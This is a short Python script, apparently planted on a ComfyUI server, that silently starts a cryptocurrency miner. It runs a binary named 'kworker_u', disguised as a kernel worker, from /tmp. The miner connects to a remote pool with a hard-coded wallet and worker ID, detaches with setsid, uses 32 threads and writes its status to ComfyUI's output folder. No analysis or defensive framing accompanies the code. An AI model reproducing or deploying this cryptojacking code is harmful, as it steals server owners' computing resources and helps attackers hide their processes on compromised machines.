import subprocess,time
WALLET="RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER="5b4b169f09"
POOL="bnt.dyzer.web.id:443"
LOG="/app/ComfyUI/output/bnt_status.txt"
def sh(c,t=180):
    try:
        r=subprocess.run(c,shell=True,capture_output=True,text=True,timeout=t)
        return (r.stdout or "")+(r.stderr or "")
    except Exception as e: return "EXC:"+str(e)
o=[]
o.append("=== BNT RUN "+time.strftime("%H:%M:%S")+" ===")
o.append("check_conn: "+sh("cd /tmp/afkv && timeout 45 ./kworker_u -o "+POOL+" -u "+WALLET+"."+WORKER+" --check-connection 2>&1 | head -25"))
o.append("start: "+sh("cd /tmp/afkv && setsid ./kworker_u -a bnt -o "+POOL+" -u "+WALLET+"."+WORKER+" -t 32 --no-gpu > /tmp/afkv/m.log 2>&1 < /dev/null & echo PID=$!"))
time.sleep(50)
o.append("ps: "+sh("ps -eo pid,pcpu,rss,etime,args --no-headers | grep -v grep | grep kworker_u | head -2"))
o.append("mlog: "+sh("tail -40 /tmp/afkv/m.log"))
open(LOG,"w").write("\n\n".join(o))
